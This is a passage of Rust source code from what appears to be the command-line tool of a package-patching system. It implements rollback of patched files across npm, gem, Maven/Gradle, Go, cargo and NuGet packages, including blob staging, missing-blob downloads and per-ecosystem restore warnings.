    let mut not_installed: Vec<String> = filtered_manifest
        .patches
        .keys()
        .filter(|purl| !all_packages.contains_key(*purl) && !undiscovered_redirects.contains(*purl))
        .cloned()
        .collect();
    not_installed.sort();

    use socket_patch_core::patch::apply::is_valid_blob_hash;

    // `--dry-run`: verification needs real blob content for an accurate
    // preview, but the preview must not leave new files in the committable
    // `.socket/blobs` (a wet run's sweep would have removed them) — so stage
    // blob reads in a throwaway sibling dir: hardlink (or copy) the
    // already-cached before-blobs in, and let any download below land there
    // too. `tempdir_in(socket_dir)` keeps it on the same filesystem for
    // hardlinks and is auto-removed on drop, like the `.socket-stage-*`
    // atomic-write siblings; one a killed run leaves behind is swept by
    // the next lock holder (`sweep_stale_stage_entries`).
    let _dry_run_blob_stage: Option<tempfile::TempDir> = if common.dry_run {
        let stage = tempfile::Builder::new()
            .prefix(&format!(
                "{}dryrun-blobs-",
                socket_patch_core::utils::socket_dir::STAGE_PREFIX
            ))
            .tempdir_in(socket_dir)
            .map_err(|e| e.to_string())?;
        let staged_path = stage.path().to_path_buf();
        // With the records the run attempts, the other records of an
        // attempted gem version: a precompiled copy patched through the
        // ruby gem's record has that record undone first, which can read
        // one of its before blobs (#2512).
        let beside = filtered_manifest.patches.iter().filter(|(key, _)| {
            Ecosystem::from_purl(key) == Some(Ecosystem::Gem)
                && attempted_purls.iter().any(|attempted| {
                    attempted != &key.as_str()
                        && strip_purl_qualifiers(attempted) == strip_purl_qualifiers(key)
                })
        });
        let beside = beside.map(|(_, patch)| patch);
        for patch in gate_manifest.patches.values().chain(beside) {
            for info in patch.files.values() {
                // Neither a created-file sentinel nor an invalid hash
                // names a blob. The gate below reports needed bad hashes.
                if !is_valid_blob_hash(&info.before_hash) {
                    continue;
                }
                let src = blobs_path.join(&info.before_hash);
                let dst = staged_path.join(&info.before_hash);
                if tokio::fs::metadata(&src).await.is_ok()
                    && !dst.exists()
                    && tokio::fs::hard_link(&src, &dst).await.is_err()
                {
                    let _ = tokio::fs::copy(&src, &dst).await;
                }
            }
        }
        blobs_path = staged_path;
        Some(stage)
    } else {
        None
    };

    // A narrowed-out source record can still have files to restore on
    // a selected platform copy. Probe only the files its undo would read.
    // Feed those files to the ordinary offline gate and download planner.
    let mut gate_manifest = std::borrow::Cow::<PatchManifest>::Borrowed(&gate_manifest);
    for target in &rollback_targets {
        use socket_patch_core::patch::gem_ext::{RubyRecord, UndoFor};
        let key = &target.purl;
        if Ecosystem::from_purl(key) != Some(Ecosystem::Gem) {
            continue;
        }
        let base = strip_purl_qualifiers(key);
        // Attribute the build against the same manifest as the rollback
        // below. Only then check whether that record was selected.
        let records = manifest
            .patches
            .iter()
            .filter(|(other, _)| strip_purl_qualifiers(other) == base)
            .map(|(other, record)| (other.as_str(), &record.files));
        if let Some(ruby) = RubyRecord::for_graft(&target.dir, key, records)
            .await
            .filter(|ruby| filtered_manifest.patches.contains_key(ruby.key))
        {
            let missing = ruby
                .missing_before_blobs(
                    &target.dir,
                    key,
                    &filtered_manifest.patches[key].files,
                    &blobs_path,
                    UndoFor::Rollback,
                )
                .await;
            if !missing.is_empty() {
                let source = &filtered_manifest.patches[ruby.key];
                let gated = gate_manifest
                    .to_mut()
                    .patches
                    .entry(ruby.key.to_owned())
                    .or_insert_with(|| {
                        let mut record = source.clone();
                        record.files.clear();
                        record
                    });
                gated.files.extend(
                    source
                        .files
                        .iter()
                        .filter(|(_, info)| missing.contains(&info.before_hash))
                        .map(|(file, info)| (file.clone(), info.clone())),
                );
                let paths = all_packages_multi.entry(ruby.key.to_owned()).or_default();
                if !paths.contains(&target.dir) {
                    paths.push(target.dir.clone());
                }
            }
        }
    }

    // Of the absent blobs, keep only those an installed file would actually
    // READ: the engine restores from a before-blob only when the on-disk
    // file exists and is not already at its original bytes —
    // `verify_file_rollback` reports `MissingBlob` exactly then (and checks
    // `AlreadyOriginal` BEFORE probing the blob). An absent blob for an
    // already-original, deleted, or locally-drifted file is never read, so
    // it must not abort the run or trigger a download; the rollback loop's
    // own per-file verification still reports those states honestly
    // (already_original / not_found / hash_mismatch).
    let absent_blobs = get_missing_before_blobs(&gate_manifest, &blobs_path).await;
    let mut missing_blobs: HashSet<String> = HashSet::new();
    let mut blob_gated_purls = HashSet::new();
    if !absent_blobs.is_empty() {
        let mut require = |purl, info: &PatchFileInfo| {
            missing_blobs.insert(info.before_hash.clone());
            blob_gated_purls.insert(purl);
        };
        let mut unresolved = HashMap::new();
        for (purl, patch) in &gate_manifest.patches {
            let mut files = patch
                .files
                .iter()
                .filter(|(_, info)| absent_blobs.contains(&info.before_hash))
                .peekable();
            if files.peek().is_none() {
                continue;
            }
            // Maven copies are probed where they are restored: the hash
            // dirs (and `~/.m2` dirs) of the expanded targets.
            let maven_paths;
            let pkg_paths = if purl.starts_with("pkg:maven/") {
                maven_paths = rollback_targets
                    .iter()
                    .filter(|t| t.purl == *purl && t.jar_leaf.is_none())
                    .map(|t| t.dir.clone())
                    .collect();
                &maven_paths
            } else {
                &all_packages_multi[purl]
            };
            // One patched copy proves a fetch is needed for this file.
            // A negative answer needs every copy, including store peers
            // that may have drifted independently of their importer.
            for (file, info) in files {
                if copy_needs_blob(purl, pkg_paths, file, info, &blobs_path).await {
                    require(purl.as_str(), info);
                } else if purl.starts_with("pkg:npm/") {
                    unresolved
                        .entry(purl.as_str())
                        .or_insert_with(Vec::new)
                        .push((file, info));
                }
            }
        }

        let primaries = unresolved
            .keys()
            .map(|&purl| {
                all_packages_multi
                    .remove_entry(purl)
                    .expect("only discovered npm copies need peer probes")
            })
            .collect();
        let peers = socket_patch_core::crawlers::npm_crawler::rollback_store_peers(
            common.read_scope(),
            primaries,
        )
        .await;
        for (purl, files) in unresolved {
            let paths = &peers[purl];
            for (file, info) in files {
                if copy_needs_blob(purl, paths, file, info, &blobs_path).await {
                    require(purl, info);
                }
            }
        }
    }
    // A malformed name cannot be fetched, even online. Only report the
    // packages that need these specific blobs and stop before downloading.
    if missing_blobs.iter().any(|hash| !is_valid_blob_hash(hash)) {
        if !common.json {
            eprintln!(
                "Error: invalid beforeHash. Restore the patch manifest before retrying rollback."
            );
        }
        missing_blobs.retain(|hash| !is_valid_blob_hash(hash));
        let mut results = missing_blob_abort_results(
            &gate_manifest,
            &missing_blobs,
            &all_packages,
            |hash| {
                format!("Invalid beforeHash {hash:?} (expected 64 hex characters). Restore the patch manifest before retrying rollback.")
            },
        );
        results.retain(|result| blob_gated_purls.contains(result.package_key.as_str()));
        return Ok(RollbackOutcome {
            success: false,
            results,
            vendored_skipped,
            not_installed,
            narrowed_out: Vec::new(),
            aborted: true,
            warnings: Vec::new(),
            superseded: Vec::new(),
        });
    }
    if !missing_blobs.is_empty() {
        // Only the packages that genuinely need a missing blob enter the
        // synthesized abort envelope — a gated sibling file that happens to
        // share a needed hash rides along, but a package none of whose
        // absent blobs are needed never fails here.
        let abort_manifest =
            manifest_subset(&gate_manifest, |purl, _| blob_gated_purls.contains(purl));
        if common.offline {
            // Errors print even under --silent ("errors only", never
            // "nothing"): in human mode this bail is the run's only
            // stderr diagnostic; `--json` mutes it and instead carries
            // the synthesized per-package failures below.
            if !common.json {
                eprintln!(
                    "Error: {} missing and --offline is set.",
                    plural(missing_blobs.len(), "blob is", "blobs are")
                );
                eprintln!("Re-run without --offline to download the original blobs.");
            }
            let results = missing_blob_abort_results(
                &abort_manifest,
                &missing_blobs,
                &all_packages,
                |hash| {
                    format!(
                        "Before blob not found: {hash} and --offline prevents fetching. \
                         Re-run without --offline to download the original blobs."
                    )
                },
            );
            return Ok(RollbackOutcome {
                success: false,
                results,
                vendored_skipped,
                not_installed,
                narrowed_out: Vec::new(),
                aborted: true,
                warnings: Vec::new(),
                superseded: Vec::new(),
            });
        }

        // The first point this run needs the network: the client's
        // advisories print here, ahead of the status line.
        let client = common.api_client(api_client).await;

        // Transient progress on stderr; the result line replaces it.
        let mut status = StatusLine::stderr(common.json, common.silent);
        status.set(format!(
            "Downloading {}",
            plural(missing_blobs.len(), "missing blob", "missing blobs")
        ));

        let fetch_result = fetch_blobs_by_hash(&missing_blobs, &blobs_path, client, None).await;

        status.finish_with(format_fetch_result(&fetch_result));

        // Re-check ONLY the needed-missing set the download targeted (built
        // from the local-go-excluded, installed-only gate above) — never the
        // full filtered manifest, which would re-introduce never-needed
        // blobs (local-go, not-installed, already-original) and spuriously
        // abort the run over a blob nothing will read.
        let mut still_missing: HashSet<String> = HashSet::new();
        for hash in &missing_blobs {
            if !is_valid_blob_hash(hash)
                || tokio::fs::metadata(blobs_path.join(hash)).await.is_err()
            {
                still_missing.insert(hash.clone());
            }
        }
        if !still_missing.is_empty() {
            // Errors print even under --silent — same contract as the
            // offline bail above (and same `--json` carrier).
            if !common.json {
                eprintln!(
                    "Error: {} not be downloaded; cannot roll back.",
                    plural(still_missing.len(), "blob could", "blobs could")
                );
            }
            // Per-hash download outcomes; a hash the fetch never reported
            // on still fails closed with the generic reason.
            let download_errors: HashMap<&str, &str> = fetch_result
                .results
                .iter()
                .filter(|r| !r.success)
                .map(|r| {
                    (
                        r.hash.as_str(),
                        r.error.as_deref().unwrap_or("unknown error"),
                    )
                })
                .collect();
            let results = missing_blob_abort_results(
                &abort_manifest,
                &still_missing,
                &all_packages,
                |hash| {
                    let why = download_errors
                        .get(hash)
                        .copied()
                        .unwrap_or("download failed");
                    format!(
                        "Before blob could not be downloaded: {hash} - {why}. \
                         Re-run once the patch API is reachable to download the original blobs."
                    )
                },
            );
            return Ok(RollbackOutcome {
                success: false,
                results,
                vendored_skipped,
                not_installed,
                narrowed_out: Vec::new(),
                aborted: true,
                warnings: Vec::new(),
                superseded: Vec::new(),
            });
        }
    }

    if all_packages.is_empty() && undiscovered_redirects.is_empty() {
        // Nothing printed here: every caller reports `not_installed` itself
        // (rollback's "had no matching installed package" warning,
        // remove's crawler-miss warning).
        //
        // `success: true` — not-installed entries already satisfy
        // rollback's end state (see `RollbackOutcome`); callers report
        // `not_installed` as an informational warning, never an exit 1.
        return Ok(RollbackOutcome {
            success: true,
            results: Vec::new(),
            vendored_skipped,
            not_installed,
            narrowed_out: narrowed_out.clone(),
            aborted: false,
            warnings: Vec::new(),
            superseded: Vec::new(),
        });
    }

    // Rollback patches
    let mut results: Vec<RollbackResult> = Vec::new();
    let mut has_errors = false;
    let mut warnings: Vec<(String, String)> = Vec::new();
    let mut superseded_left: Vec<String> = Vec::new();

    // The restores show as counted progress: a large tree of copies takes
    // a while. Nothing prints while the line is up: a failure prints here
    // only under `--silent`, where there is no line, and the line comes
    // down before a gem's native extension is rebuilt, which reports its
    // own progress.
    let mut restoring = StatusLine::stderr(common.json, common.silent);
    let verb = if common.dry_run {
        "Checking packages"
    } else {
        "Rolling back packages"
    };
    for (done, target) in rollback_targets.iter().enumerate() {
        restoring.progress(verb, done, rollback_targets.len());
        let (purl, pkg_path) = (&target.purl, &target.dir);
        let patch = match filtered_manifest.patches.get(purl) {
            Some(p) => p,
            None => continue,
        };

        // Local go drops the project-local `replace`-redirect; Maven
        // restores each expanded copy (`rollback_maven_target`);
        // everything else — npm/pypi/gem and cargo (vendored or registry
        // cache) — restores in place from before-blobs.
        let result = if purl.starts_with("pkg:maven/") {
            Box::pin(rollback_maven_target(
                target,
                patch,
                &blobs_path,
                socket_dir,
                common,
            ))
            .await
        } else {
            match try_rollback_local_go(purl, pkg_path, patch, common).await {
                Some(r) => r,
                None => {
                    use socket_patch_core::patch::gem_ext;
                    let is_gem = Ecosystem::from_purl(purl) == Some(Ecosystem::Gem);
                    // A gem's files go back through `rollback_gem_patch`,
                    // which first puts back a build an earlier release made
                    // over a binary the record itself brings, and removes a
                    // build input `apply` added rather than restoring it.
                    let mut result = if is_gem {
                        // The ruby gem's record of the same version, when
                        // this run rolls it back too: the build it left on
                        // a precompiled copy is undone first (#2512). A
                        // rollback of the platform record alone leaves the
                        // other record's patch on the copy.
                        let base = strip_purl_qualifiers(purl);
                        let ruby_record = gem_ext::RubyRecord::for_graft(
                            pkg_path,
                            purl,
                            manifest
                                .patches
                                .iter()
                                .filter(|(key, _)| strip_purl_qualifiers(key) == base)
                                .map(|(key, record)| (key.as_str(), &record.files)),
                        )
                        .await;
                        if ruby_record
                            .is_some_and(|ruby| !filtered_manifest.patches.contains_key(ruby.key))
                        {
                            gem_ext::protected_ruby_build(purl, pkg_path)
                        } else {
                            gem_ext::rollback_gem_patch(
                                common.read_scope(),
                                purl,
                                pkg_path,
                                &patch.files,
                                &blobs_path,
                                common.dry_run,
                                ruby_record,
                            )
                            .await
                        }
                    } else {
                        rollback_package_patch(
                            common.read_scope(),
                            purl,
                            pkg_path,
                            &patch.files,
                            &blobs_path,
                            common.dry_run,
                        )
                        .await
                    };
                    // A gem whose native extension `apply` rebuilt gets its
                    // original compiled extension back with its sources
                    // (#1996).
                    if result.success && !common.dry_run && is_gem {
                        let env = gem_ext::RubyEnv {
                            cwd: common.cwd.clone(),
                            rebuild: !common.no_gem_native_rebuild,
                            offline: common.offline,
                            progress: common.gem_build_progress(),
                        };
                        restoring.finish();
                        if let Err(e) = gem_ext::restore_original_build(pkg_path, &env).await {
                            result.success = false;
                            result.error = Some(format!("{}: {e}", gem_ext::RESTORE_FAILED_CODE));
                        }
                    }
                    result
                }
            }
        };

        if let Some(warning) = unconsumed_m2_skip(target, &result) {
            warnings.push(warning);
            continue;
        }
        let files = target.files.as_ref().unwrap_or(&patch.files);
        let mut result = result;
        if let Some(warning) = superseded_record_skip(target, &result, files, superseded).await {
            // The superseded primary never reached its store copies; one
            // still at this record's patched bytes (Bun's orphaned
            // isolated-store entry, #1084) is restored here, or fails the
            // run and keeps the record, before the record is dropped.
            match socket_patch_core::patch::rollback::rollback_store_copies_holding_patch(
                common.read_scope(),
                purl,
                pkg_path,
                files,
                &blobs_path,
                common.dry_run,
            )
            .await
            {
                Some(copies) if !copies.success => result = copies,
                restored => {
                    warnings.push(warning);
                    superseded_left.push(purl.clone());
                    results.extend(restored);
                    continue;
                }
            }
        }
        if !result.success {
            has_errors = true;
            // Under --silent (the summary muted) this line is the run's
            // only failure diagnostic ("errors only", never "nothing").
            // Otherwise the failure is reported once, in the summary's
            // "Failed to roll back:" section plus a closing stderr error
            // (or by `remove`).
            if common.silent && !common.json {
                eprintln!(
                    "{}",
                    format_rollback_failure(
                        purl,
                        result.error.as_deref().unwrap_or("unknown error")
                    )
                );
            }
        }
        results.push(result);
    }
    restoring.finish();

    // Redirects the crawler never saw (see `undiscovered_redirects` above):
    // roll the redirect back from the manifest alone. `package_path` is the
    // project root — what gets dropped is the `go.mod` directive + the
    // project-local copy, not anything under a package store.
    for purl in &undiscovered_redirects {
        let Some(patch) = filtered_manifest.patches.get(purl) else {
            continue;
        };
        let Some(result) = try_rollback_local_go(purl, &common.cwd, patch, common).await else {
            continue;
        };
        if !result.success {
            has_errors = true;
            // Same contract as the in-place loop above.
            if common.silent && !common.json {
                eprintln!(
                    "{}",
                    format_rollback_failure(
                        purl,
                        result.error.as_deref().unwrap_or("unknown error")
                    )
                );
            }
        }
        results.push(result);
    }

    // Dropping a `replace` leaves a committed vendor/modules.txt recording
    // it, which breaks every vendored build until it is regenerated (#343).
    if !common.dry_run
        && results
            .iter()
            .any(|r| r.success && is_local_go(&r.package_key, common))
    {
        let none = std::collections::HashMap::new();
        warnings.extend(
            socket_patch_core::vendor::go_consumer_sync::audit_warnings(&common.cwd, &none).await,
        );
    }

    // The restored crates' compiled copies in this project's build cache
    // still hold the patched code cargo keyed on the package id (#387).
    if !common.dry_run {
        warnings.extend(
            socket_patch_core::utils::cargo_build_cache::invalidate_project(
                common.read_scope(),
                &common.cwd,
                results
                    .iter()
                    .filter(|r| r.success && !r.files_rolled_back.is_empty())
                    .map(|r| r.package_key.as_str()),
            ),
        );
    }

    // A NuGet package's copies in this project's build output still hold
    // the patched file until the project is built again: the mirror of
    // apply's check (#2198). Read-only; a package an earlier run restored
    // counts too, and a global run has no project to search. A rollback
    // that makes way for another patch says so: the package is patched
    // again by the same run.
    let held = match &selection {
        InnerSelection::Scope {
            replacing: true, ..
        } => socket_patch_core::utils::nuget_output_copies::Held::Replaced,
        _ => socket_patch_core::utils::nuget_output_copies::Held::Patched,
    };
    let stale_output = socket_patch_core::utils::nuget_output_copies::audit(
        common.read_scope(),
        &common.cwd,
        restored_nuget_packages(&results, manifest, held),
    )
    .await;
    warnings.extend(stale_output.warnings());

    superseded_left.sort();
    superseded_left.dedup();
    Ok(RollbackOutcome {
        success: !has_errors,
        results,
        vendored_skipped,
        not_installed,
        narrowed_out,
        aborted: false,
        warnings,
        superseded: superseded_left,
    })
}

/// The NuGet packages of `results` with the files that hold their original
/// bytes now, restored by this run or found that way, for the build-output
/// check: a copy still holding a file's patched bytes is stale, and holds
/// `held` (the patched file, or the file of a patch this run replaces). A
/// dry run's would-restore file is not there yet.
fn restored_nuget_packages(
    results: &[RollbackResult],
    manifest: &PatchManifest,
    held: socket_patch_core::utils::nuget_output_copies::Held,
) -> Vec<socket_patch_core::utils::nuget_output_copies::PatchedPackage> {
    use socket_patch_core::patch::rollback::VerifyRollbackStatus;
    use socket_patch_core::utils::nuget_output_copies::PatchedPackage;
    let mut packages = Vec::new();
    for result in results {
        if !result.success || Ecosystem::from_purl(&result.package_key) != Some(Ecosystem::Nuget) {
            continue;
        }
        let Some(record) = manifest.patches.get(&result.package_key) else {
            continue;
        };
        let mut package = PatchedPackage::new(&result.package_key, Path::new(&result.package_path));
        for (key, info) in &record.files {
            let restored = result.files_rolled_back.contains(key)
                || result
                    .files_verified
                    .iter()
                    .any(|v| v.file == *key && v.status == VerifyRollbackStatus::AlreadyOriginal);
            if restored {
                package.track(key, held, &info.after_hash, &info.before_hash);
            }
        }
        if !package.is_empty() {
            packages.push(package);
        }
    }
    packages
}

/// One copy `rollback_patches_inner` restores.
#[derive(Debug, Clone)]
struct CopyTarget {
    purl: String,
    dir: PathBuf,
    /// Maven: the record's files as joined onto `dir` (a Gradle hash dir's
    /// keys are bare file names). `None`: the manifest record's files.
    files: Option<HashMap<String, PatchFileInfo>>,
    /// Maven member-keyed record: the jar under `dir` to restore whole.
    jar_leaf: Option<String>,
    /// A `~/.m2` copy this Gradle-only build never reads
    /// (`JvmScope::split`'s `m2_ignored`). Restored when it holds this
    /// record's patched bytes, but a copy that verifies as neither side
    /// or has no backup here is left with a `gradle_m2_copy_not_restored`
    /// warning (`unconsumed_m2_skip`), never a failure.
    unconsumed_m2: bool,
}

impl CopyTarget {
    fn plain(purl: &str, dir: &Path) -> Self {
        Self {
            purl: purl.to_string(),
            dir: dir.to_path_buf(),
            files: None,
            jar_leaf: None,
            unconsumed_m2: false,
        }
    }
}

/// The run warning that replaces a failed restore of an unconsumed
/// `~/.m2` copy ([`CopyTarget::unconsumed_m2`]), when it failed before
/// writing anything because the copy holds bytes that are neither side of
/// this record (another build re-patched it, or `mvn install` rebuilt it),
/// lacks a file, or is a swapped jar whose original this project never
/// backed up. `None` for any other result, which is reported as usual —
/// including a file that is there but cannot be read or stat'd, which may
/// still hold this record's patched bytes.
fn unconsumed_m2_skip(target: &CopyTarget, result: &RollbackResult) -> Option<(String, String)> {
    if !target.unconsumed_m2 || result.success || !result.files_rolled_back.is_empty() {
        return None;
    }
    // A file that is there but could not be read or stat'd (EACCES, EISDIR,
    // ELOOP…) may still hold this record's patched bytes: leaving it would
    // let `remove` drop the record and its before-blobs with the shared
    // copy still patched, so it fails the run like any unverifiable copy.
    if result
        .files_verified
        .iter()
        .any(|v| v.status == VerifyRollbackStatus::NotFound && !v.is_absent())
    {
        return None;
    }
    let refused = result
        .files_verified
        .iter()
        .any(|v| v.status == VerifyRollbackStatus::HashMismatch || v.is_absent())
        || result
            .error
            .as_deref()
            .is_some_and(|e| e.starts_with("jvm_jar_backup_missing"));
    refused.then(|| {
        (
            "gradle_m2_copy_not_restored".to_string(),
            format!(
                "{}: left the ~/.m2 copy at {} as it is; this Gradle-only build does not \
                 read it ({})",
                target.purl,
                target.dir.display(),
                result.error.as_deref().unwrap_or("it cannot be restored")
            ),
        )
    })
}

/// The run warning that replaces a failed in-place restore of a manifest
/// record a live hosted pin superseded ([`superseded_by_hosted`]), when it
/// failed before writing anything because the installed copy holds bytes
/// that are neither side of the record (the superseding patch's, after a
/// reinstall), lacks a file, or is a Gradle hash directory this record
/// never patched (`gradle_rollback_hash_mismatch` with no file at the
/// record's patched bytes). The hosted leg's lock restore and the reinstall
/// it asks for unwind that copy; restoring the record's original bytes over
/// the superseding patch's would only mix the two. `None` for any other
/// result: a copy still holding the record's patched bytes (including a
/// swapped jar with no backup, `jvm_jar_backup_missing`) is restored or
/// fails as usual, and so does a file that cannot be read.
async fn superseded_record_skip(
    target: &CopyTarget,
    result: &RollbackResult,
    files: &HashMap<String, PatchFileInfo>,
    superseded: &HashMap<String, String>,
) -> Option<(String, String)> {
    let wired = superseded.get(&target.purl)?;
    if result.success || !result.files_rolled_back.is_empty() {
        return None;
    }
    if result
        .files_verified
        .iter()
        .any(|v| v.status == VerifyRollbackStatus::NotFound && !v.is_absent())
    {
        return None;
    }
    let mismatched = result
        .files_verified
        .iter()
        .any(|v| v.status == VerifyRollbackStatus::HashMismatch || v.is_absent());
    // A Gradle hash directory is refused before verification when the
    // record's before-blob does not hash to its name: normally the
    // superseding patch's own download, which this record never patched.
    // It is left only if no file there still holds the record's patched
    // bytes (a corrupt blob for the directory the record DID patch fails
    // as usual).
    let foreign_gradle_dir = result
        .error
        .as_deref()
        .is_some_and(|e| e.starts_with("gradle_rollback_hash_mismatch"))
        && !holds_patched_bytes(target, files).await;
    (mismatched || foreign_gradle_dir).then(|| {
        (
            "rollback_record_superseded".to_string(),
            format!(
                "{}: the recorded patch is superseded by the lockfile-wired hosted patch {wired}; \
                 left the installed copy at {} to the lockfile restore (the next \
                 package-manager install puts the original files back)",
                target.purl,
                target.dir.display()
            ),
        )
    })
}

/// Whether any of `files` in `target`'s copy is at the record's patched
/// bytes, or cannot be checked (an unsafe key, a read error other than
/// "not found"), which may hide them.
async fn holds_patched_bytes(target: &CopyTarget, files: &HashMap<String, PatchFileInfo>) -> bool {
    for (file, info) in files {
        let key = maven_target_key(&target.purl, &target.dir, file);
        let rel = Path::new(key.strip_prefix("package/").unwrap_or(key));
        if rel.as_os_str().is_empty()
            || !rel
                .components()
                .all(|c| matches!(c, std::path::Component::Normal(_)))
        {
            return true;
        }
        // FIFO-safe: a FIFO or device planted at the leaf is refused, not
        // opened (a bare read would block forever), and counts as possibly
        // patched below.
        match socket_patch_core::utils::fs::read_regular_to_bytes(&target.dir.join(rel)).await {
            Ok(bytes) => {
                if socket_patch_core::hash::git_sha256::compute_git_sha256_from_bytes(&bytes)
                    == info.after_hash
                {
                    return true;
                }
            }
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
            Err(_) => return true,
        }
    }
    false
}

/// [`holds_patched_bytes`] for the copy of `purl` at `dir`, for a caller
/// that holds a failed [`RollbackResult`] and not its target.
pub(crate) async fn copy_holds_patched_bytes(
    purl: &str,
    dir: &Path,
    files: &HashMap<String, PatchFileInfo>,
) -> bool {
    holds_patched_bytes(&CopyTarget::plain(purl, dir), files).await
}

/// Whether the copy at `dir` is one the record with `files` accounts for
/// whole: every file is at the record's patched or original bytes (a file
/// the patch adds may be absent) and at least one is at the patched
/// bytes. A file at any other bytes, a missing original file, an unsafe
/// key or an unreadable file makes it `false`.
pub(crate) async fn copy_carries_record(
    dir: &Path,
    files: &HashMap<String, PatchFileInfo>,
) -> bool {
    let mut patched = false;
    for (file, info) in files {
        let rel = Path::new(file.strip_prefix("package/").unwrap_or(file));
        if rel.as_os_str().is_empty()
            || !rel
                .components()
                .all(|c| matches!(c, std::path::Component::Normal(_)))
        {
            return false;
        }
        match socket_patch_core::utils::fs::read_regular_to_bytes(&dir.join(rel)).await {
            Ok(bytes) => {
                let hash =
                    socket_patch_core::hash::git_sha256::compute_git_sha256_from_bytes(&bytes);
                if hash == info.after_hash {
                    patched = true;
                } else if hash != info.before_hash {
                    return false;
                }
            }
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
                if !info.before_hash.is_empty() {
                    return false;
                }
            }
            Err(_) => return false,
        }
    }
    patched
}

async fn copy_needs_blob(
    purl: &str,
    paths: &[PathBuf],
    file: &str,
    info: &PatchFileInfo,
    blobs: &Path,
) -> bool {
    for dir in paths {
        let key = maven_target_key(purl, dir, file);
        let result = verify_file_rollback(dir, key, info, blobs).await;
        if result.status == VerifyRollbackStatus::MissingBlob {
            return true;
        }
    }
    false
}

/// The key `file` of a Maven record as it is joined onto `dir`: a Gradle
/// hash dir holds the bare file name (`package/` dropped).
fn maven_target_key<'a>(purl: &str, dir: &Path, file: &'a str) -> &'a str {
    if purl.starts_with("pkg:maven/")
        && socket_patch_core::patch::sidecars::maven::is_gradle_hash_dir(dir)
    {
        file.trim_start_matches("package/")
    } else {
        file
    }
}

/// Maven rollback targets, per `(base purl, copy)` group: the variants the
/// copy holds (`select_installed_variants`, which expands a Gradle version
/// dir through `installed_copies`), each expanded into the hash dirs
/// holding its files — or, for a member-keyed record, into every copy of
/// its jar. A copy holding none of a group's variants' files is not an
/// install of them and is skipped; one that holds files no variant
/// matches attempts every variant, so verification reports the mismatch.
/// Returns the targets and the variants no copy kept (narrowed out).
async fn maven_rollback_targets(
    groups: &[((String, PathBuf), Vec<&String>, bool)],
    manifest: &PatchManifest,
) -> (Vec<CopyTarget>, Vec<String>) {
    use socket_patch_core::crawlers::gradle_cache::{expands, installed_copies_detailed};
    use socket_patch_core::patch::jvm_jar::{self, RecordShape};

    let mut targets = Vec::new();
    let mut considered: HashSet<String> = HashSet::new();
    let mut kept: HashSet<String> = HashSet::new();
    for ((_, copy), purls, unconsumed_m2) in groups {
        let unconsumed_m2 = *unconsumed_m2;
        let candidates: Vec<(&str, &HashMap<String, PatchFileInfo>)> = purls
            .iter()
            .filter_map(|purl| {
                manifest
                    .patches
                    .get(*purl)
                    .map(|p| (purl.as_str(), &p.files))
            })
            .collect();
        considered.extend(candidates.iter().map(|(p, _)| p.to_string()));
        let mut expanded: Vec<(String, Vec<CopyTarget>)> = Vec::new();
        for (purl, files) in &candidates {
            let mut out = Vec::new();
            match jvm_jar::classify(purl, files) {
                RecordShape::Members { jar_leaf } => {
                    for dir in jvm_jar::jar_copies(copy, &jar_leaf) {
                        out.push(CopyTarget {
                            purl: purl.to_string(),
                            dir,
                            files: None,
                            jar_leaf: Some(jar_leaf.clone()),
                            unconsumed_m2,
                        });
                    }
                }
                // A Gradle version dir, or an Ivy artifact dir whose
                // module keeps classifier jars in sibling type dirs.
                RecordShape::Leaf if expands(copy) => {
                    for (dir, files) in installed_copies_detailed(copy, files).targets {
                        out.push(CopyTarget {
                            purl: purl.to_string(),
                            dir,
                            files: Some(files),
                            jar_leaf: None,
                            unconsumed_m2,
                        });
                    }
                }
                RecordShape::Leaf => {
                    let present = files
                        .keys()
                        .any(|k| copy.join(k.trim_start_matches("package/")).exists());
                    if present {
                        out.push(CopyTarget {
                            unconsumed_m2,
                            ..CopyTarget::plain(purl, copy)
                        });
                    }
                }
            }
            if !out.is_empty() {
                expanded.push((purl.to_string(), out));
            }
        }
        if expanded.is_empty() {
            continue;
        }
        let winners: HashSet<String> = if candidates.len() == 1 {
            expanded.iter().map(|(p, _)| p.clone()).collect()
        } else {
            let matched = select_installed_variants(copy, &candidates).await;
            if matched.is_empty() {
                expanded.iter().map(|(p, _)| p.clone()).collect()
            } else {
                matched
                    .iter()
                    .map(|&i| candidates[i].0.to_string())
                    .collect()
            }
        };
        for (purl, out) in expanded {
            if winners.contains(&purl) {
                kept.insert(purl);
                targets.extend(out);
            }
        }
    }
    let mut narrowed: Vec<String> = considered.difference(&kept).cloned().collect();
    narrowed.sort();
    (targets, narrowed)
}

/// Roll back one Maven target: a member-keyed record restores its whole
/// jar (`jvm_jar::rollback_jar_swap`); a leaf record restores its files
/// from before-blobs, `~/.m2` checksum files put back to the restored bytes.
/// A restored Gradle hash-dir file must hash to its directory's name (the
/// sha1 Gradle verified when it downloaded it): a before-blob that does not
/// is refused with `gradle_rollback_hash_mismatch` before anything is
/// written, so the patched file is left as it is.
async fn rollback_maven_target(
    target: &CopyTarget,
    patch: &PatchRecord,
    blobs_path: &Path,
    socket_dir: &Path,
    common: &GlobalArgs,
) -> RollbackResult {
    use socket_patch_core::crawlers::gradle_cache::pristine;
    use socket_patch_core::patch::jvm_jar::{rollback_jar_swap, JarRestore};
    use socket_patch_core::patch::sidecars::{maven as maven_sidecars, SidecarRecord};

    if let Some(jar_leaf) = &target.jar_leaf {
        let restore = JarRestore {
            purl: &target.purl,
            jar_leaf,
            files: &patch.files,
            socket_dir,
            dry_run: common.dry_run,
            offline: common.offline,
        };
        return rollback_jar_swap(&restore, std::slice::from_ref(&target.dir))
            .await
            .into_iter()
            .next()
            .expect("one result per copy");
    }
    let files = target.files.as_ref().unwrap_or(&patch.files);
    let gradle = maven_sidecars::is_gradle_hash_dir(&target.dir);
    let keys: Vec<String> = files.keys().cloned().collect();
    let pre = if gradle || common.dry_run {
        None
    } else {
        Some(maven_sidecars::snapshot(&target.dir, &keys).await)
    };
    let hash = target
        .dir
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or_default();
    if gradle {
        // Check the before-blobs before anything is written, so a refusal
        // really leaves the patched file in place (and a re-run refuses
        // again); read-only, so a dry run predicts it too. A blob that is
        // missing, not a regular file or named by an invalid hash is left
        // to `rollback_package_patch`, whose verify step refuses it without
        // reading through it.
        for (file, info) in files {
            if !socket_patch_core::patch::apply::is_valid_blob_hash(&info.before_hash) {
                continue;
            }
            let blob = blobs_path.join(&info.before_hash);
            if !tokio::fs::symlink_metadata(&blob)
